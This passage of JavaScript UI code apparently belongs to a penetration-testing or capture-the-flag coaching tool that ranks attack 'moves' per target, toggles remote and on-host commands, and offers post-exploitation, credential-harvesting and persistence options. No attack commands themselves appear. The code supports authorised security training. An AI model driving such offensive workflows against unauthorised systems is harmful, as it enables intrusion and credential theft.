      nsSel = { id: null, idx: 0, locus: null, userLocus: false, userCmd: false, userCard: false, batchSelected: false, individualCredFocus: null, individualCredTarget: null, _renderTarget: curRenderTarget, _renderActLen: curRenderActLen };
      nsOpen = {};
      if (eng) clearForeignMethodStepPins(eng, curRenderTargetIp);
    } else {
      if (typeof nsSel._renderActLen === 'number' && nsSel._renderActLen !== curRenderActLen) {
        nsSel.userCmd = false;
        nsSel.manualMethodStep = -1;
        nsSel.manualReviewStep = -1;
        nsSel.batchSelected = false;
        nsSel.individualCredFocus = null;
        nsSel.individualCredTarget = null;
      }
      nsSel._renderTarget = curRenderTarget;
      nsSel._renderActLen = curRenderActLen;
    }
    var aboveFoldComplete = (compState.complete && !compState.allTargetsComplete && hasUntestedHostForCred(eng, params))
      ? onFlow.filter(function (a) { return a.id === 'validate-credential'; })
      : [];
    var leadOnFlowMove = aboveFoldComplete[0] || onFlow[0] || null;
    var selectable = onFlow.concat(comingUp).concat(reportChecks);
    var selMove = nsSel.id ? selectable.filter(function (a) { return a.id === nsSel.id; })[0] : null;
    if (selMove && !nsSel.userCard && leadOnFlowMove && selMove.id !== leadOnFlowMove.id) {
      selMove = null;
    }
    if (!selMove) {
      selMove = leadOnFlowMove || selectable[0] || null;
      nsSel.id = selMove ? selMove.id : null;
      nsSel.userLocus = false;
      nsSel.userCmd = false;
      nsSel.userCard = false;
      var initFacts = (!c.target && selMove && selMove.resolvedContext && selMove.resolvedContext.facts) ? selMove.resolvedContext.facts : facts;
      var initParams = (!c.target && selMove && selMove.resolvedContext && selMove.resolvedContext.params) ? selMove.resolvedContext.params : params;
      var initTgt = (selMove && selMove.contextTarget) || (initParams && initParams.target) || '';
      if (!c.target && initTgt) nsSel.target = initTgt;
      var initFilled = selMove ? OBOL.command.fillAll(selMove, initFacts, fillOptsForTarget(eng, initParams, initTgt, selMove)) : [];
      var initPinnedMethodIdx = (selMove && !isGuidedStepperMove(selMove)) ? getPinnedMethodStep(eng, selMove.id, initTgt) : -1;
      nsSel.locus = selMove ? effectiveLocus(selMove, initFacts, initFilled, OBOL.pack.defaultCommandLocus(selMove, initFacts)) : null;
      if (initPinnedMethodIdx >= 0 && selMove && selMove.commands && selMove.commands[initPinnedMethodIdx]) {
        nsSel.idx = initPinnedMethodIdx;
        nsSel.userCmd = true;
        nsSel.locus = OBOL.pack.commandLocus(selMove.commands[initPinnedMethodIdx]);
      } else {
        nsSel.idx = selMove ? firstCmdIndexForLocus(selMove, nsSel.locus, initFacts, initFilled) : 0;
      }
      if (selMove && isGuidedStepperMove(selMove) && selMove.commands && selMove.commands[nsSel.idx]) {
        nsSel.locus = OBOL.pack.commandLocus(selMove.commands[nsSel.idx]);
      }
    } else {
      var selIsStepper = isGuidedStepperMove(selMove);
      var selCmds = selMove.commands || [];
      var selFacts = (!c.target && selMove.resolvedContext && selMove.resolvedContext.facts) ? selMove.resolvedContext.facts : facts;
      var selParams = (!c.target && selMove.resolvedContext && selMove.resolvedContext.params) ? selMove.resolvedContext.params : params;
      var selTargetForFill = selMove.contextTarget || (selParams && selParams.target) || '';
      if (!c.target && selTargetForFill) nsSel.target = selTargetForFill;
      var selFilled = OBOL.command.fillAll(selMove, selFacts, fillOptsForTarget(eng, selParams, selTargetForFill, selMove));
      if (!nsSel.locus || !nsSel.userLocus) nsSel.locus = OBOL.pack.defaultCommandLocus(selMove, selFacts);
      if (!nsSel.userLocus) nsSel.locus = effectiveLocus(selMove, selFacts, selFilled, nsSel.locus);
      var selPinnedMethodIdx = !selIsStepper ? getPinnedMethodStep(eng, selMove.id, selTargetForFill) : -1;
      if (selPinnedMethodIdx >= 0 && selCmds[selPinnedMethodIdx]
        && (!nsSel.userLocus || OBOL.pack.commandLocus(selCmds[selPinnedMethodIdx]) === nsSel.locus)) {
        nsSel.idx = selPinnedMethodIdx;
        nsSel.userCmd = true;
        nsSel.locus = OBOL.pack.commandLocus(selCmds[selPinnedMethodIdx]);
      }
      // Re-point a stale selection: out of range, OR a command that has since settled (a run-once probe now
      // hidden), OR one still gated on an unearned fact (now hidden), OR one that no longer matches the
      // active locus. Without this the canvas would keep showing a command the card no longer offers, and
      // the selected card would show no active row.
      var selCur = selCmds[nsSel.idx];
      var selEpoch = (OBOL.pack && OBOL.pack.accessEpoch && selFacts) ? OBOL.pack.accessEpoch(selFacts) : '';
      var selCmdFacts = (selCur && selFacts && selFacts.forAction) ? selFacts.forAction(selMove, selCur) : selFacts;
      var selCtx = (selCmdFacts && selCmdFacts._resolvedContext) || selMove.resolvedContext || (selFacts && selFacts._resolvedContext);
      var selTgt = selMove.contextTarget || (selCtx && selCtx.target) || (selParams && selParams.target) || '';
      var selPinnedIdx = (selIsStepper && eng.ui && eng.ui.seqStepByAction && typeof eng.ui.seqStepByAction[selMove.id] === 'number')
        ? eng.ui.seqStepByAction[selMove.id] : -1;
      var selPinnedSeq = selPinnedIdx >= 0;
      var selCheckFn = ((selIsStepper || (selCur && selCur.method_step >= 1)) && OBOL.command && OBOL.command.commandRanExactOrSig)
        ? OBOL.command.commandRanExactOrSig
        : OBOL.command.commandWasRun;
      var selWasTried = selCur ? (
        selCheckFn(((selFilled[nsSel.idx] && (selFilled[nsSel.idx].filled || selFilled[nsSel.idx].run)) || ''), eng.activities || [], selParams, selTgt, selEpoch)
        || cmdWasTriedInEpoch(selMove, selCur, selFilled[nsSel.idx], eng, selEpoch, selTgt, selCtx)
      ) : false;
      var selIsManualMethod = !!(selCur && ((selPinnedMethodIdx >= 0 && selPinnedMethodIdx === nsSel.idx) || (nsSel.userCmd && nsSel.manualMethodStep === nsSel.idx)));
      var selDefaultIdx = firstCmdIndexForLocus(selMove, nsSel.locus, selFacts, selFilled);
      if (!nsSel.batchSelected && (nsSel.idx >= selCmds.length
        || (!selIsManualMethod && OBOL.pack.commandSettled(selCur, selCmdFacts))
        || (!selIsManualMethod && cmdGated(selFilled[nsSel.idx]))
        || (!selIsStepper && selCur && OBOL.pack.commandLocus(selCur) !== nsSel.locus)
        || (selPinnedSeq && nsSel.idx !== selPinnedIdx)
        || (!nsSel.userCmd && !selPinnedSeq && (selWasTried || (selPinnedMethodIdx < 0 && nsSel.idx !== selDefaultIdx))))) {
        nsSel.idx = selDefaultIdx;
      }
      if (selIsStepper && selCmds[nsSel.idx]) {
        nsSel.locus = OBOL.pack.commandLocus(selCmds[nsSel.idx]);
      }
    }
    if (mOpen && nsSel.id) nsOpen[nsSel.id] = true;   // the focused card is always one of the open set
    function cardOpts(a, i, section) {
      var badge = actionTargetLabel(a, facts, eng, c.target);
      var open = mOpen ? (!!nsOpen[a.id] || a.id === nsSel.id) : (a.id === nsSel.id);
      var comingWaitNote = '';
      if (section === 'coming') {
        var privDenyInfo = _flagPrivilegeDenialInfo(a.id, facts, eng, (OBOL.pack && OBOL.pack.accessEpoch) ? OBOL.pack.accessEpoch(facts) : '', c.target);
        if (privDenyInfo) {
          comingWaitNote = 'Waiting on ' + privDenyInfo.privRole + ' privilege to read ' + privDenyInfo.path;
        }
      }
      return { rank: section === 'ready' ? (i + 1) : 0, selected: open, suggested: section === 'ready' && i === 0, targetBadge: badge, focusMode: focusMode, comingNote: comingWaitNote };
    }

    // Narrow screens are best-effort: the two-column coach + canvas really wants width. Say so plainly
    // (shown only under the single-column breakpoint) and tell a phone user where the field notes land.
    html += '<p class="ns-mobile-note">The Cockpit is designed for a larger screen. On a phone it still works: tap a move to expand its commands, and its full field notes appear lower down.</p>';

    if (wsPending) {
      html += '<div class="ws-gate-notice">'
        + '<span><strong>Moves Locked Until Step 0 Is Acknowledged:</strong> Copy the working-directory command above (or click <em>Opt Out / Skip Setup</em>) to unlock the Cockpit.</span>'
        + '<button type="button" class="btn-ghost ws-done">Skip &amp; Unlock Moves</button>'
        + '</div>';
    }

    html += '<div class="ns-coach' + (wsPending ? ' ws-gated' : '') + '"><div class="ns-main">';

    var swBanner = (eng && eng.ui && eng.ui.lastAutoFocusSwitch) || null;
    if (swBanner && swBanner.toIp && swBanner.toIp === c.target) {
      var swFromLbl = swBanner.fromHost ? (swBanner.fromHost + ' (' + swBanner.fromIp + ')') : swBanner.fromIp;
      var swToLbl = swBanner.toHost ? (swBanner.toHost + ' (' + swBanner.toIp + ')') : swBanner.toIp;
      var swMsgHtml = swBanner.reason === 'host-complete'
        ? ('Host <code>' + esc(swFromLbl) + '</code> complete - Cockpit is now focused on <code>' + esc(swToLbl) + '</code>.')
        : (swBanner.fromIp
          ? ('Switched from <code>' + esc(swFromLbl) + '</code> - Cockpit is now focused on <code>' + esc(swToLbl) + '</code>.')
          : ('Opening sweep complete - Cockpit is now focused on <code>' + esc(swToLbl) + '</code>.'));
      html += '<div class="ns-autofocus-banner" role="status">'
        + '<div class="ns-autofocus-text"><strong>Target Switched:</strong> ' + swMsgHtml + '</div>'
        + '<div class="ns-autofocus-actions">'
        + (swBanner.fromIp ? ('<button type="button" class="btn-ghost btn-sm" data-autofocus-back="' + esc(swBanner.fromIp) + '">&lt;- Stay on ' + esc(swBanner.fromHost || swBanner.fromIp) + '</button>') : '')
        + '<button type="button" class="btn-ghost btn-sm" data-autofocus-dismiss="1" aria-label="Dismiss target switch notice">Got it</button>'
        + '</div>'
        + '</div>';
    }

    var siblingRec = c.target ? findActionableSiblingRecommendation(eng, c.target, facts, onFlow, compState, flagsOn) : null;
    if (siblingRec) {
      var sibLbl = siblingRec.hostname ? (siblingRec.hostname + ' (' + siblingRec.ip + ')') : siblingRec.ip;
      html += '<div class="ns-actionable-sibling-banner" role="note" data-sibling-ip="' + esc(siblingRec.ip) + '">'
        + '<div class="ns-sibling-text"><strong>Actionable Admin / Shell Path Ready on <code>' + esc(sibLbl) + '</code>:</strong> ' + esc(siblingRec.reason) + ' (current target only shows <code>' + esc(siblingRec.topTitle) + '</code>).</div>'
        + '<button type="button" class="btn-primary btn-sm" data-switch-target-callout="' + esc(siblingRec.ip) + '">Switch to ' + esc(siblingRec.ip) + '</button>'
        + '</div>';
    }

    // Diagnostic Fix Cards for active blocker.* errors
    var coachFixCards = renderCoachFixCards(facts);
    if (coachFixCards) {
      html += coachFixCards;
    }

    if (compState.complete) {
      html += renderCompletionBanner(compState, onFlow.length);
    }

    var READY_CAP = 8;
    if (compState.complete) {
      var drawerMoves = aboveFoldComplete.length
        ? onFlow.filter(function (a) { return a.id !== 'validate-credential'; })
        : onFlow;
      if (aboveFoldComplete.length) {
        html += '<div class="ns-grid">';
        aboveFoldComplete.forEach(function (a, i) { html += nsCard(a, facts, params, cardOpts(a, i, 'ready')); });
        html += '</div>';
      }
      if (drawerMoves.length) {
        html += '<details class="ns-section ns-complete-drawer"><summary>Explore Optional Post-Exploitation &amp; Persistence Moves (' + drawerMoves.length + ')</summary>'
          + '<p class="ns-section-note">All required flags for this target are secured. These optional post-compromise, credential harvesting, and persistence moves remain available if you want to explore further.</p>'
          + '<div class="ns-grid">';
        drawerMoves.forEach(function (a, i) { html += nsCard(a, facts, params, cardOpts(a, i + aboveFoldComplete.length, 'ready')); });
        html += '</div></details>';
      }
    } else if (onFlow.length) {
      var top = onFlow.slice(0, READY_CAP), rest = onFlow.slice(READY_CAP);
      html += '<div class="ns-grid">';
      top.forEach(function (a, i) { html += nsCard(a, facts, params, cardOpts(a, i, 'ready')); });
      html += '</div>';
      if (rest.length) {
        html += '<details class="ns-more"' + (rest.some(function (a) { return a.id === nsSel.id; }) ? ' open' : '') + '><summary>' + rest.length + ' more ready, lower priority right now</summary><div class="ns-grid">';
        rest.forEach(function (a, i) { html += nsCard(a, facts, params, cardOpts(a, i + READY_CAP, 'ready-rest')); });
        html += '</div></details>';
      }
    } else {
      html += '<div class="ns-empty">No ready moves yet. Paste a scan on the Evidence route, or add a target fact, and the Cockpit will rank your next commands here.</div>';
    }

    if (comingUp.length) {
      html += '<details class="ns-section ns-comingup"' + (!compState.complete && comingUp.some(function (a) { return a.id === nsSel.id; }) ? ' open' : '') + '><summary>Coming Up, eligible but ahead of your frontier (' + comingUp.length + ')</summary><div class="ns-grid">';
      comingUp.forEach(function (a, i) { html += nsCard(a, facts, params, cardOpts(a, i, 'coming')); });
      html += '</div></details>';
    }

    if (reportChecks.length) {
      html += '<details class="ns-section ns-reportchecks"' + (!compState.complete && reportChecks.some(function (a) { return a.id === nsSel.id; }) ? ' open' : '') + '><summary>Report Checks, for the writeup (' + reportChecks.length + ')</summary>'
        + '<p class="ns-section-note">Info-only checks that do not move the box forward (SPF/DMARC, security headers, TLS, CORS). Run them when you are tidying up the report.</p><div class="ns-grid">';
      reportChecks.forEach(function (a, i) { html += nsCard(a, facts, params, cardOpts(a, i, 'report')); });
      html += '</div></details>';
    }

    // the aspirational roadmap of capability-unlocks (contingency doctors/vulns excluded by the engine)
    if (!compState.complete) {
      html += nsOpensStrip(opens);
    }

    html += '</div>'; // .ns-main
    html += '<aside class="ns-canvas" id="ns-canvas" aria-label="Field notes for the selected move" aria-live="polite">'
      + nsCanvasHtml(selMove, nsSel.idx, facts, params) + '</aside>';
    html += '</div>'; // .ns-coach

    html += '</section>';
    return html;
  }

  function mounted(ctx) {
    // The router replaces #view's innerHTML each render but REUSES the #view element, so delegated
    // listeners bound on it would stack on every re-render - the Paste-Output toggle would then fire
    // an even number of times (open->closed = no-op) and ingests would duplicate. Bind on the coach's
    // own container instead: it's recreated on each render, so its listeners die with the old DOM.
    var mount = ctx.mount.querySelector('.coach') || ctx.mount;

    var opensMore = mount.querySelector('.ns-opens-more');
    if (opensMore) {
      opensMore.addEventListener('toggle', function () {
        if (!opensMore.open) return;
        var slot = opensMore.querySelector('[data-opens-deferred="1"]');
        if (slot && _deferredOpensMoreHtml) {
          slot.removeAttribute('data-opens-deferred');
          slot.innerHTML = _deferredOpensMoreHtml;
        }
      });
    }

    // Background-load the ~1MB sample-output fixtures (off the critical boot path) so "See It Run" can
    // show a real example run and its output in the field notes. When they land, repaint the open card.
    if (!(OBOL.study && OBOL.study.replayFor) && OBOL.lazy && OBOL.lazy.loadGroup) {
      OBOL.lazy.loadGroup('studydata').then(function () {
        try { if (OBOL.study && OBOL.study.replayFor && nsSel && nsSel.id) repaintCanvas(); } catch (e) {}
      });
    }

    // ---- Next Steps card grid: select a card (glow follows), toggle Remote/On-Host, pick a command.
    // These update the DOM and the canvas IN PLACE (no full re-render) so scroll and focus are preserved.
    function freshCtx() {
      var activeTarget = OBOL.store.activeTarget ? OBOL.store.activeTarget() : null;
      var targetIp = activeTarget || nsSel.target;
      if (!targetIp && mount) {
        var selCardEl = mount.querySelector('.ns-card.selected');
        if (selCardEl) targetIp = selCardEl.getAttribute('data-context-target') || '';
      }
      if (!activeTarget && !targetIp) {
        var coachComp = computeCoach(null);
        var firstCard = (coachComp && coachComp.onFlow && coachComp.onFlow[0]) || null;
        if (firstCard && firstCard.resolvedContext) {
          return {
            facts: firstCard.resolvedContext.facts,
            pack: OBOL.packs.actions(),
            params: firstCard.resolvedContext.params,
            resolved: firstCard.resolvedContext,
            targetIp: firstCard.contextTarget || (firstCard.resolvedContext.params && firstCard.resolvedContext.params.target) || ''
          };
        }
      }
      var facts = (targetIp && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(targetIp) : OBOL.store.factSet();
      var params = Object.assign({}, (OBOL.store.active() || {}).params || {});
      if (targetIp) params.target = targetIp;
      var resolved = null;
      if (OBOL.store.resolvedContext) {
        resolved = OBOL.store.resolvedContext({target:targetIp || params.target,facts:facts});
        facts = resolved.facts; params = resolved.params;
      }
      return { facts: facts, pack: OBOL.packs.actions(), params: params, resolved: resolved, targetIp: targetIp || params.target || '' };
    }
    function moveById(pack, id, fx) {
      var found = pack.filter(function (a) { return a.id === id; })[0];
      if (!found || !fx || !fx.resolved) return found;
      var bound = Object.create(found);
      bound.resolvedContext = fx.resolved;
      bound.contextTarget = fx.targetIp || '';
      return bound;
    }
    function hydrateCard(card, move, fx, filled) {
      if (!card.hasAttribute('data-body-deferred')) return;
      var holder = document.createElement('div');
      holder.innerHTML = nsCard(move, fx.facts, fx.params, {selected:true,filled:filled,focusMode:nsFocusMode(),targetBadge:card.getAttribute('data-context-target') || fx.targetIp || ''});
      card.insertBefore(holder.querySelector('.ns-body'), card.querySelector('.ns-foot'));
      card.removeAttribute('data-body-deferred');
    }
    function repaintCanvas() {
      var el = mount.querySelector('#ns-canvas'); if (!el) return;
      var fx = freshCtx(); var m = moveById(fx.pack, nsSel.id, fx);
      el.innerHTML = nsCanvasHtml(m, nsSel.idx, fx.facts, fx.params);
    }
    function selectCard(card) {
      var id = card.getAttribute('data-action'); if (!id) return;
      nsSel.target = card.getAttribute('data-context-target') || null;
      var fx = freshCtx(); var m = moveById(fx.pack, id, fx); if (!m) return;
      if (nsSel.id !== id) {
        _manualPillarMoveId = null;
        nsSel.individualCredFocus = null;
        nsSel.individualCredTarget = null;
      }
      nsSel.id = id;
      nsSel.userCard = true;
      nsSel.userLocus = false;
      nsSel.userCmd = false;
      nsSel.batchSelected = false;
      var mFilled = OBOL.command.fillAll(m, fx.facts, fillOptsForTarget(OBOL.store.active(), fx.params, fx.targetIp, m));
      nsSel.locus = effectiveLocus(m, fx.facts, mFilled, OBOL.pack.defaultCommandLocus(m, fx.facts));
      nsSel.idx = firstCmdIndexForLocus(m, nsSel.locus, fx.facts, mFilled);
      if (isGuidedStepperMove(m) && m.commands && m.commands[nsSel.idx]) {
        nsSel.locus = OBOL.pack.commandLocus(m.commands[nsSel.idx]);
      }
      hydrateCard(card, m, fx, mFilled);
      // glow + expand follow the selection
      Array.prototype.forEach.call(mount.querySelectorAll('.ns-card.selected'), function (o) {
        o.classList.remove('selected', 'is-glow', 'ns-bloom'); o.setAttribute('aria-expanded', 'false');
      });
      card.classList.add('selected', 'is-glow'); card.setAttribute('aria-expanded', 'true');
      // one-shot bloom shimmer ONLY on an explicit open - never on toggle/command clicks or re-render
      card.classList.remove('ns-bloom'); void card.offsetWidth; card.classList.add('ns-bloom');
      setTimeout(function () { card.classList.remove('ns-bloom'); }, 3600);
      // apply the move's default locus to its command rows + mark the preferred command active
      syncCardLocus(card, nsSel.locus);
      repaintCanvas();
    }
    function refreshCardPrep(card) {
      if (!card) return;
      var actionId = card.getAttribute('data-action');
      if (!actionId) return;
      var fx = freshCtx();
      var m = moveById(fx.pack, actionId, fx);
      if (!m) return;
      var activeEng = OBOL.store.active() || {};
      var dirs = OBOL.workspace.tokens(activeEng);
      var cardTgt = card.getAttribute('data-context-target') || (fx.params && fx.params.target) || '';
      var filled = OBOL.command.fillAll(m, fx.facts, fillOptsForTarget(activeEng, fx.params, cardTgt, m));
      var newPrepHtml = prepBlock(m, fx.facts, dirs, nsSel.locus || 'remote', nsSel.idx, filled, cardTgt);
      var oldPrep = card.querySelector('.move-prep:not([data-cmd-prep])');
      if (oldPrep && newPrepHtml) {
        var h = document.createElement('div');
        h.innerHTML = newPrepHtml;
        if (h.firstElementChild) oldPrep.parentNode.replaceChild(h.firstElementChild, oldPrep);
      } else if (oldPrep && !newPrepHtml) {
        oldPrep.parentNode.removeChild(oldPrep);
      } else if (!oldPrep && newPrepHtml) {
        var cmdsWrap = card.querySelector('.ns-sweep-bar') || card.querySelector('.ns-web-strip') || card.querySelector('.ns-cmds');
        if (cmdsWrap && cmdsWrap.parentNode) {
          var h2 = document.createElement('div');
          h2.innerHTML = newPrepHtml;
          if (h2.firstElementChild) cmdsWrap.parentNode.insertBefore(h2.firstElementChild, cmdsWrap);
        }
      }
    }
    function syncCardLocus(card, locus) {
      var pcOpenEl = card.querySelector('.ns-path-chooser:not([hidden])');
      if (pcOpenEl) {
        var activeStepEl = pcOpenEl.querySelector('.ns-pc-step.active') || pcOpenEl.querySelector('.ns-pc-step:not(.done)') || pcOpenEl.querySelector('.ns-pc-step');
        if (activeStepEl) {
          Array.prototype.forEach.call(pcOpenEl.querySelectorAll('.ns-pc-step'), function (s) { s.classList.remove('active'); });
          activeStepEl.classList.add('active');
          nsSel.idx = parseInt(activeStepEl.getAttribute('data-cmd-index'), 10) || 0;
          nsSel.locus = activeStepEl.getAttribute('data-locus') || locus || 'remote';
          var miPc = card.querySelector('.move-ingest');
          if (miPc) miPc.setAttribute('data-cmd', activeStepEl.getAttribute('data-cmd') || '');
          refreshCardPrep(card);
          return;
        }
      }
      var tgl = card.querySelector('.ns-toggle');
      if (tgl) Array.prototype.forEach.call(tgl.querySelectorAll('button'), function (b) {
        var on = b.getAttribute('data-locus') === locus;
        b.classList.toggle('on', on); b.setAttribute('aria-pressed', on ? 'true' : 'false');
      });
      if (card.querySelector('.ns-method-tabs') || card.querySelector('.ns-method-stepper') || card.querySelector('.ns-more-ways')) {
        var curActiveRow = card.querySelector('.ns-cmd.active') || card.querySelector('.ns-cmd:not([hidden])');
        if (curActiveRow) {
          curActiveRow.classList.add('active');
          var miTab = card.querySelector('.move-ingest');
          if (miTab) {
            miTab.setAttribute('data-cmd', curActiveRow.getAttribute('data-cmd') || (curActiveRow.querySelector('[data-copy]') && curActiveRow.querySelector('[data-copy]').getAttribute('data-copy')) || '');
          }
        }
        refreshCardPrep(card);
        return;
      }
      var spans = !!tgl, first = -1;
      Array.prototype.forEach.call(card.querySelectorAll('.ns-cmd'), function (row) {
        var rl = row.getAttribute('data-locus');
        var show = !spans || rl === locus;
        if (show) { row.removeAttribute('hidden'); if (first < 0) first = parseInt(row.getAttribute('data-cmd-index'), 10); }
        else row.setAttribute('hidden', '');
        row.classList.remove('active');
      });
      if (first >= 0) {
        var keep = card.querySelector('.ns-cmd:not([hidden])[data-cmd-index="' + nsSel.idx + '"]');
        var chosenIdx = keep ? nsSel.idx : first;
        nsSel.idx = chosenIdx;
        var active = keep || card.querySelector('.ns-cmd[data-cmd-index="' + chosenIdx + '"]');
        if (active) active.classList.add('active');
        var lead = active;
        var mi = card.querySelector('.move-ingest');
        if (mi && lead) mi.setAttribute('data-cmd', lead.getAttribute('data-cmd') || (lead.querySelector('[data-copy]') && lead.querySelector('[data-copy]').getAttribute('data-copy')) || '');
      }
      refreshCardPrep(card);
    }
    // Floating outcome toast -> minimized pill: auto-settle after 3.8s, click pill to expand/collapse, click × to dismiss
    var outcomeWidget = mount.querySelector('.coach-outcome-widget');
    if (outcomeWidget && outcomeWidget.classList.contains('is-toast')) {
      clearTimeout(_outcomeToastTimer);
      var toastRid = outcomeWidget.getAttribute('data-receipt-id') || '';
      _outcomeToastTimer = setTimeout(function () {
        _seenOutcomeToast[toastRid] = true;
        if (outcomeWidget && outcomeWidget.classList) outcomeWidget.classList.remove('is-toast');
      }, 3800);
    }
    U.on(mount, 'click', '.coach-outcome-pill', function (e, t) {
      var fl = t.closest('.coach-outcome-widget');
      if (!fl) return;
      clearTimeout(_outcomeToastTimer);
      var rid = fl.getAttribute('data-receipt-id') || '';
      _seenOutcomeToast[rid] = true;
      var willExpand = !fl.classList.contains('is-expanded');
      fl.classList.remove('is-toast');
      fl.classList.toggle('is-expanded', willExpand);
      _expandedOutcomes[rid] = willExpand;
      t.setAttribute('aria-expanded', willExpand ? 'true' : 'false');
      var chev = t.querySelector('.coach-outcome-chev');
      if (chev) chev.textContent = willExpand ? '▾' : '▴';
    });
    U.on(mount, 'click', '.coach-flash-x', function (e, t) {
      clearTimeout(_outcomeToastTimer);
      var fl = t.closest('.coach-flash');
      if (fl) {
        var rid = fl.getAttribute('data-receipt-id') || '';
        _dismissedOutcomes[rid] = true;
        delete _expandedOutcomes[rid];
        if (OBOL.credbar && typeof OBOL.credbar.clearNotice === 'function') OBOL.credbar.clearNotice();
        fl.remove();
      }
    });
    U.on(mount, 'click', '[data-dismiss-cred-notice]', function (e, t) {
      if (OBOL.credbar && typeof OBOL.credbar.clearNotice === 'function') OBOL.credbar.clearNotice();
      var card = t.closest('.credential-next');
      var wrap = t.closest('.coach-outcome-credbar');
      if (card) card.remove();
      if (wrap && !wrap.children.length) wrap.remove();
    });
    // Open the clicked card and make it the focus, WITHOUT closing the other open cards (multi-open mode).
    function openCardKeepOthers(card) {
      var id = card.getAttribute('data-action'); if (!id) return;
      nsSel.target = card.getAttribute('data-context-target') || null;
      var fx = freshCtx(); var m = moveById(fx.pack, id, fx); if (!m) return;
      if (nsSel.id !== id) {
        _manualPillarMoveId = null;
        nsSel.individualCredFocus = null;
        nsSel.individualCredTarget = null;
      }
      nsOpen[id] = true; nsSel.id = id; nsSel.userLocus = false; nsSel.userCmd = false; nsSel.batchSelected = false;
      var mFilled = OBOL.command.fillAll(m, fx.facts, fillOptsForTarget(OBOL.store.active(), fx.params, fx.targetIp, m));
      nsSel.locus = effectiveLocus(m, fx.facts, mFilled, OBOL.pack.defaultCommandLocus(m, fx.facts));
      nsSel.idx = firstCmdIndexForLocus(m, nsSel.locus, fx.facts, mFilled);
      if (isGuidedStepperMove(m) && m.commands && m.commands[nsSel.idx]) {
        nsSel.locus = OBOL.pack.commandLocus(m.commands[nsSel.idx]);
      }
      hydrateCard(card, m, fx, mFilled);
      Array.prototype.forEach.call(mount.querySelectorAll('.ns-card.selected'), function (o) { o.classList.remove('is-glow'); });
      card.classList.add('selected', 'is-glow'); card.setAttribute('aria-expanded', 'true');
      card.classList.remove('ns-bloom'); void card.offsetWidth; card.classList.add('ns-bloom');
      setTimeout(function () { card.classList.remove('ns-bloom'); }, 3600);
      syncCardLocus(card, nsSel.locus); repaintCanvas();
    }
    // Collapse one open card (multi-open mode). If it was the focused card, move focus to another open one.
    function collapseCard(card) {
      var id = card.getAttribute('data-action');
      card.classList.remove('selected', 'is-glow', 'ns-bloom'); card.setAttribute('aria-expanded', 'false');
      if (id) delete nsOpen[id];
      if (id === nsSel.id) {
        var nextId = Object.keys(nsOpen)[0];
        var nextCard = nextId ? mount.querySelector('.ns-card[data-action="' + nextId + '"]') : null;
        if (nextCard) openCardKeepOthers(nextCard);
      }
    }
    // click a card (but not an interactive control inside it) to open it
    U.on(mount, 'click', '.ns-card', function (e, t) {
      if (e.target.closest('.ns-cmd') || e.target.closest('.ns-pc-wrap') || e.target.closest('.ns-toggle') || e.target.closest('button') || e.target.closest('a') || e.target.closest('input') || e.target.closest('select') || e.target.closest('textarea') || e.target.closest('summary') || e.target.closest('.ns-chip-lib')) return;
      if (nsMultiOpen()) { if (t.classList.contains('selected')) collapseCard(t); else openCardKeepOthers(t); }
      else if (!t.classList.contains('selected')) selectCard(t);
    });
    U.on(mount, 'keydown', '.ns-card', function (e, t) {
      if ((e.key === 'Enter' || e.key === ' ') && !e.target.closest('button, a, input, select, textarea, summary, .ns-pc-wrap')) {
        e.preventDefault();
        if (nsMultiOpen()) { if (t.classList.contains('selected')) collapseCard(t); else openCardKeepOthers(t); }
        else if (!t.classList.contains('selected')) selectCard(t);
      }
    });
    // multi-open pill toggle + "collapse to one"
    U.on(mount, 'click', '#ns-multiopen', function () {
      var on = !nsMultiOpen();
      if (!on) nsOpen = nsSel.id ? (function () { var o = {}; o[nsSel.id] = true; return o; })() : {};
      OBOL.store.update(function (eng) { eng.ui = eng.ui || {}; eng.ui.nsMultiOpen = on; }, 'ui');
      OBOL.router.render();
    });
    // focus mode pill toggle
    U.on(mount, 'click', '#ns-focusmode', function () {
      var on = !nsFocusMode();
      OBOL.store.update(function (eng) { eng.ui = eng.ui || {}; eng.ui.nsFocusMode = on; }, 'ui');
      OBOL.router.render();
    });
    U.on(mount, 'click', '[data-ns-collapse]', function () {
      nsOpen = nsSel.id ? (function () { var o = {}; o[nsSel.id] = true; return o; })() : {};
      OBOL.router.render();
    });
    // Remote / On-Host toggle inside the open card
    U.on(mount, 'click', '.ns-toggle button', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var card = t.closest('.ns-card'); if (!card) return;
      var actId = card.getAttribute('data-action');
      var nextLocus = t.getAttribute('data-locus');
      nsSel.id = actId;
      nsSel.locus = nextLocus;
      nsSel.userLocus = true;
      nsSel.userCmd = false;
      nsSel.manualMethodStep = -1;
      nsSel.batchSelected = false;
      nsSel.individualCredFocus = null;
      nsSel.individualCredTarget = null;
      OBOL.store.update(function (eng) {
        if (eng.ui && eng.ui.methodStepByAction) delete eng.ui.methodStepByAction[actId];
        if (eng.ui && eng.ui.methodKeyByAction) delete eng.ui.methodKeyByAction[actId];
      }, 'ui');
      var fx = freshCtx(); var m = moveById(fx.pack, actId, fx);
      if (m) nsSel.idx = firstCmdIndexForLocus(m, nsSel.locus, fx.facts);
      refreshCardSweep(card, actId);
      repaintCanvas();
    });
    function refreshCardSweep(card, actionId) {
      var fx = freshCtx();
      var m = moveById(fx.pack, actionId, fx);
      if (!m) { OBOL.router.render(); return; }
      var holder = document.createElement('div');
      holder.innerHTML = nsCard(m, fx.facts, fx.params, {
        selected: true,
        focusMode: nsFocusMode(),
        targetBadge: card.getAttribute('data-context-target') || fx.targetIp || ''
      });
      var newBody = holder.querySelector('.ns-body');
      var oldBody = card.querySelector('.ns-body');
      if (newBody && oldBody && oldBody.parentNode) {
        oldBody.parentNode.replaceChild(newBody, oldBody);
      }
      syncCardLocus(card, nsSel.locus);
      repaintCanvas();
    }
    U.on(mount, 'click', '[data-sweep-token]', function (e, t) {
      var bar = t.closest('.ns-sweep-bar');
      var card = t.closest('.ns-card');
      if (!bar || !card) return;
      var actionId = bar.getAttribute('data-sweep-action') || card.getAttribute('data-action');
      var sig = bar.getAttribute('data-sweep-sig') || '';
      var allIps = (bar.getAttribute('data-sweep-all') || '').split(',').filter(Boolean);
      var tok = t.getAttribute('data-sweep-token') || '';
      var isSubnet = t.getAttribute('data-sweep-subnet') === '1';
      var curPressed = [];
      Array.prototype.forEach.call(bar.querySelectorAll('.sweep-chip[aria-pressed="true"]'), function (btn) {
        var bTok = btn.getAttribute('data-sweep-token');
        if (bTok) curPressed.push(bTok);
      });
      var nextTokens = [];
      if (isSubnet) {
